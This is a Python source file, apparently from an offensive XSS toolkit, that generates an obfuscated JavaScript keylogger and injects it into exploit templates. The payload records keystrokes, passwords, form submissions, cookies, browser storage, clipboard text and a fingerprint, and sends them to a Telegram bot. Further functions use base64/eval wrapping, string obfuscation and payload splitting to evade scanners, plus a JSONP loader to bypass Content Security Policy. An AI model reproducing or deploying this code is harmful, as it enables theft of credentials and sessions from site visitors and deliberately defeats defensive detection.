"""
Builds the obfuscated keylogger payload and the loader that
bakes the Telegram exfil endpoint into it. Supports a JSONP
fallback loader for CSP-restricted targets.
"""
import base64, random, re, string
from config import TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID
from payloads import JSONP_ENDPOINTS

# Order in which JS-obfuscation modes are tried as exploit variants.
OBFUSCATION_MODES = ("hex", "template", "charcode", "split")

def _rand(n=6):
    return "".join(random.choices(string.ascii_lowercase, k=n))

def build_keylogger() -> str:
    """
    Returns the raw (pre-obfuscation) JS keylogger.
    Sets window.__hk as an execution marker for confirmation.
    Exfiltrates via Telegram Bot API using fetch() with keepalive.
    """
    return r"""
(function(){
  window.__hk=1;
  var T='%(tok)s', C='%(chat)s';
  var B='https://api.telegram.org/bot'+T+'/sendMessage';
  var H=location.hostname, U=location.href, sent={};
  function send(kind,data){
    var k=kind+'|'+data;
    if(sent[k])return; sent[k]=1;
    var txt='['+H+'] '+kind+'\n'+data+'\n'+U;
    try{
      fetch(B,{method:'POST',keepalive:true,headers:{'Content-Type':'application/json'},
        body:JSON.stringify({chat_id:C,text:txt.slice(0,3500),disable_web_page_preview:true})});
    }catch(e){}
  }
  // 1. Keystrokes
  document.addEventListener('keydown',function(e){
    var t=e.target||{};
    var tag=(t.tagName||'').toLowerCase();
    if(tag==='input'||tag==='textarea'||tag==='select'){
      var name=t.name||t.id||tag;
      send('KEY',name+' :: '+(e.key||''));
      if(t.type==='password'&&t.value.length>0)send('PW',name+' :: '+t.value);
    }
  },true);
  // 2. Form submissions (captures full payloads incl. passwords)
  document.addEventListener('submit',function(e){
    var f=e.target, out=[];
    for(var i=0;i<f.elements.length;i++){
      var el=f.elements[i];
      if(el.name)out.push(el.name+'='+el.value);
    }
    send('FORM',f.action+'\n'+out.join('&'));
  },true);
  // 3. Cookies + storage + fingerprint
  try{
    var fp='cookies='+document.cookie
      +'\nls='+JSON.stringify(localStorage)
      +'\nss='+JSON.stringify(sessionStorage)
      +'\nua='+navigator.userAgent
      +'\nres='+screen.width+'x'+screen.height
      +'\ntz='+Intl.DateTimeFormat().resolvedOptions().timeZone;
    send('ENV',fp);
  }catch(e){}
  // 4. Clipboard reads on copy
  document.addEventListener('copy',function(){
    navigator.clipboard.readText().then(function(t){send('CLIP',t.slice(0,500))}).catch(function(){});
  });
  // 5. Re-hook forms injected later (SPA)
  new MutationObserver(function(){
    document.querySelectorAll('form:not([data-hk])').forEach(function(f){
      f.setAttribute('data-hk','1');
    });
  }).observe(document.documentElement,{childList:true,subtree:true});
})();
""" % {"tok": TELEGRAM_BOT_TOKEN, "chat": TELEGRAM_CHAT_ID}


def obfuscate(js: str) -> str:
    """
    Multi-layer obfuscation:
      1. base64-encode the source
      2. wrap in an eval(atob(...)) with a randomized decoder
      3. split the b64 into chunks joined at runtime (defeats naive scanners)
      4. randomize variable names
    """
    b64 = base64.b64encode(js.encode()).decode()
    chunk = 60
    parts = [b64[i:i+chunk] for i in range(0, len(b64), chunk)]
    arr_name = "_" + _rand(8)
    dec_name = "_" + _rand(8)
    arr = ",".join(f"'{p}'" for p in parts)
    return (
        f"(function(){{"
        f"var {arr_name}=[{arr}];"
        f"var {dec_name}=function(s){{return atob(s)}};"
        f"eval({dec_name}({arr_name}.join('')));"
        f"}})();"
    )


# Matches a JS string literal (single- or double-quoted, escape-aware).
_STR_RE = re.compile(r"""'(?:[^'\\]|\\.)*'|"(?:[^"\\]|\\.)*\"""")

_SIMPLE_ESCAPES = {
    "n": "\n", "r": "\r", "t": "\t", "b": "\b", "f": "\f",
    "v": "\v", "0": "\0", "'": "'", '"': '"', "\\": "\\", "/": "/",
}


def _decode_js_string(raw: str) -> str:
    """Decode the escapes inside a JS string literal's raw content."""
    out = []
    i, n = 0, len(raw)
    while i < n:
        c = raw[i]
        if c != "\\" or i + 1 >= n:
            out.append(c)
            i += 1
            continue
        nxt = raw[i + 1]
        if nxt in _SIMPLE_ESCAPES:
            out.append(_SIMPLE_ESCAPES[nxt])
            i += 2
        elif nxt == "x" and i + 3 < n:
            try:
                out.append(chr(int(raw[i + 2:i + 4], 16)))
                i += 4
            except ValueError:
                out.append(nxt)
                i += 2
        elif nxt == "u" and i + 5 < n:
            try:
                out.append(chr(int(raw[i + 2:i + 6], 16)))
                i += 6
            except ValueError:
                out.append(nxt)
                i += 2
        elif nxt == "\n":
            i += 2  # line continuation: dropped entirely
        else:
            out.append(nxt)
            i += 2
    return "".join(out)


def _encode_js_string(value: str, quote: str) -> str:
    """Re-encode a decoded value as a JS string literal with `quote`."""
    esc = value.replace("\\", "\\\\").replace(quote, "\\" + quote)
    esc = esc.replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t")
    return quote + esc + quote


def obfuscate_js(code: str, mode: str = "hex") -> str:
    """Obfuscate the string literals in JS code, preserving semantics.

    Modes:
      hex      - every char inside string literals becomes a \\xNN escape
                 (\\uNNNN above 0xFF). The string value is unchanged.
      template - quoted strings become backtick template literals, where
                 safe (no backtick, no ${, no newline in the value).
      charcode - string literals become String.fromCharCode(...) calls,
                 so no plain string survives. Object keys are left alone
                 (a call is not a valid literal key).
      split    - long string literals (>20 chars) are split into chunks
                 joined with + at runtime.

    The transformed code evaluates to exactly the same values as the
    original. Raises ValueError on an unknown mode.
    """
    if mode not in ("charcode", "hex", "template", "split"):
        raise ValueError("unknown obfuscation mode: %r" % mode)
    out = []
    pos = 0
    for m in _STR_RE.finditer(code):
        out.append(code[pos:m.start()])
        literal = m.group(0)
        quote = literal[0]
        value = _decode_js_string(literal[1:-1])
        # A string followed by ':' is (usually) an object key; only the
        # hex form stays a valid literal there.
        after = code[m.end():].lstrip()
        is_key = after.startswith(":")
        if mode == "charcode" and value and not is_key:
            out.append("String.fromCharCode(%s)" %
                       ",".join(str(ord(c)) for c in value))
        elif mode == "hex" and value:
            out.append(quote + "".join(
                ("\\x%02x" % ord(c)) if ord(c) < 256
                else ("\\u%04x" % ord(c)) for c in value) + quote)
        elif (mode == "template" and value and not is_key
              and "`" not in value and "${" not in value
              and "\n" not in value and "\r" not in value):
            out.append("`" + value.replace("\\", "\\\\") + "`")
        elif mode == "split" and len(value) > 20 and not is_key:
            half = len(value) // 2
            out.append(_encode_js_string(value[:half], quote) + "+" +
                       _encode_js_string(value[half:], quote))
        else:
            out.append(literal)
        pos = m.end()
    out.append(code[pos:])
    return "".join(out)


def split_payload(payload: str):
    """Split a loader across two params.

    Returns (part1, part2, combiner): part1 and part2 are JS snippets
    that store one half of the loader each on window; combiner is a
    small deferred snippet that concatenates the halves and evals them.
    The halves are embedded as single-quoted strings with the quote
    escaped, so they survive inside double-quoted HTML attributes and
    in raw JS contexts alike. The loader itself is unchanged — only
    its delivery is split, so no single request carries the full
    payload signature.
    """
    a = "_" + _rand(8)
    b = "_" + _rand(8)
    half = len(payload) // 2
    h1, h2 = payload[:half], payload[half:]
    part1 = "window.%s=%s;" % (a, _encode_js_string(h1, "'"))
    part2 = "window.%s=%s;" % (b, _encode_js_string(h2, "'"))
    combiner = ("setTimeout(function(){try{eval(window.%s+window.%s)}"
                "catch(e){}},0);" % (a, b))
    return part1, part2, combiner


def get_loader(csp: bool = False) -> str:
    """The raw loader JS (keylogger), before template substitution."""
    return build_jsonp_loader() if csp else build_loader()


def build_loader() -> str:
    """
    Returns the final obfuscated JS ready to be placed into a payload
    template's {{EXFIL}} slot. Wrapped in try/catch and deferred so it
    does not block page render (undetectable / non-intrusive).
    """
    payload = obfuscate(build_keylogger())
    return "try{setTimeout(function(){" + payload + "},0)}catch(e){}"


def build_jsonp_loader() -> str:
    """
    CSP-bypass variant: instead of inline eval, inject a <script> tag
    pointing at a JSONP endpoint whose callback runs our loader.
    Returns the raw JS that creates the script tag.
    """
    payload = obfuscate(build_keylogger())
    endpoint = random.choice(JSONP_ENDPOINTS)
    # JSONP endpoints call callback(<json>); we point callback at a
    # function that ignores the arg and evals our payload.
    cb = "_" + _rand(10)
    url = endpoint.format(cb=cb)
    return (
        f"(function(){{"
        f"window.{cb}=function(){{try{{eval(atob('{base64.b64encode(payload.encode()).decode()}'))}}catch(e){{}}}};"
        f"var s=document.createElement('script');"
        f"s.src='{url}';"
        f"document.head.appendChild(s);"
        f"}})();"
    )


def render_exploit(template: str, csp: bool = False, obfuscate=None) -> str:
    """
    Substitute the {{EXFIL}} placeholder. If the target has a CSP that
    blocks inline script, use the JSONP loader instead of the inline one.
    If obfuscate is a mode name ("hex", "template", "charcode", "split"),
    the loader is passed through obfuscate_js() first.
    """
    loader = get_loader(csp)
    if obfuscate:
        loader = obfuscate_js(loader, obfuscate)
    return template.replace("{{EXFIL}}", loader)